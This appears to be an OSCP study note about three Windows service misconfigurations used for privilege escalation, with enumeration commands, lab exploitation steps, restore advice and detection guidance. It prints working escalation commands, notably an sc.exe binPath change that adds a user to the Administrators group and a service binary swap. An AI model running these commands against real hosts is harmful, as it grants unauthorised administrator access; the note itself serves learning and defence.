---
lang: en
title: "Windows services: three misconfigurations to tell apart"
date: 2026-12-27 08:30:00 +0100
categories: [OSCP Notes, Privilege Escalation]
tags: [oscp, windows, privilege-escalation, services]
description: "Service permissions, writable binaries and unquoted paths: how to confirm each one, use it in a lab and fix it."
---

## When to use this

With a standard account on a Windows host, when a service running as `LocalSystem` or another privileged account can be influenced. WinPEAS often reports all three cases below side by side, but they need different rights.

## Quick commands

List the services with their account and their path:

```powershell
Get-CimInstance Win32_Service | Select-Object Name, StartName, State, StartMode, PathName
sc.exe qc VulnSvc
sc.exe sdshow VulnSvc
```

Check what your account can change, on the service and on its file:

```bat
accesschk.exe /accepteula -uwcqv %USERNAME% *
icacls "C:\Program Files\Vendor\service.exe"
```

## How it works

| What you can change | Case |
|---|---|
| The service configuration (`SERVICE_CHANGE_CONFIG` or `SERVICE_ALL_ACCESS`) | 1. Weak service permissions |
| The executable, or its folder | 2. Writable binary |
| A folder earlier in an unquoted path | 3. Unquoted path |

### 1. Weak service permissions

The service manager runs whatever `binPath` says, with the account of the service. Note the original value first, and put it back at the end:

```bat
sc.exe qc VulnSvc
sc.exe config VulnSvc binPath= "cmd /c net localgroup Administrators labuser /add"
sc.exe stop VulnSvc
sc.exe start VulnSvc
net localgroup Administrators
sc.exe config VulnSvc binPath= "\"C:\Program Files\Vendor\service.exe\""
```

`sc.exe start` returns error 1053 here, and that is expected: the command ran, but it did not answer the service manager as a real service would. Check the result, not the message.

### 2. Writable binary

The configuration is protected but the file is not. The service must be stopped first, because a running executable is locked:

```bat
sc.exe stop VulnSvc
copy "C:\Program Files\Vendor\service.exe" C:\Windows\Temp\service.bak
copy /Y C:\Windows\Temp\test.exe "C:\Program Files\Vendor\service.exe"
sc.exe start VulnSvc
```

If only the folder is writable, the same result can come from a DLL that the program looks for there and does not find. Process Monitor, on a copy of the program in your lab, shows which one.

### 3. Unquoted path

For `C:\Program Files\Vendor App\service.exe` without quotes, Windows tries in this order:

1. `C:\Program.exe`
2. `C:\Program Files\Vendor.exe`
3. `C:\Program Files\Vendor App\service.exe`

So you need write access to `C:\` or to `C:\Program Files\`, **not** to `Vendor App`: a file placed there is never tried by this mechanism. Standard users have neither by default, which is why most findings of this kind lead nowhere. It becomes real when the software is installed in a custom folder with loose permissions.

```powershell
Get-CimInstance Win32_Service |
  Where-Object { $_.PathName -notmatch '^"' -and $_.PathName -match '^[^"]* [^"]*\.exe' -and $_.PathName -notmatch '^C:\\Windows' } |
  Select-Object Name, StartName, StartMode, PathName
```

## Common mistakes

- **`sc` instead of `sc.exe` in Windows PowerShell.** There, `sc` is an alias of `Set-Content`.
- **No space after `binPath=`.** The space is part of the syntax.
- **No way to restart the service.** Changing the configuration is not enough: check the start and stop rights, or whether the service starts with the machine.
- **Not restoring.** Put the original path or file back and note the change in the report.

## Detection and mitigation

- Give `SERVICE_CHANGE_CONFIG`, `WRITE_DAC` and `WRITE_OWNER` to administrators only.
- Install software in folders that standard users cannot write to, and quote every service path.
- Run services with a virtual account or a gMSA rather than `LocalSystem` when possible.
- Watch changes to `ImagePath` under `HKLM\SYSTEM\CurrentControlSet\Services` (Sysmon event 13), and services whose parent process starts `cmd.exe`.

## References

- [sc.exe config (Microsoft)](https://learn.microsoft.com/windows-server/administration/windows-commands/sc-config)
- [AccessChk (Sysinternals)](https://learn.microsoft.com/sysinternals/downloads/accesschk)
- [MITRE ATT&CK T1574: Hijack Execution Flow](https://attack.mitre.org/techniques/T1574/)
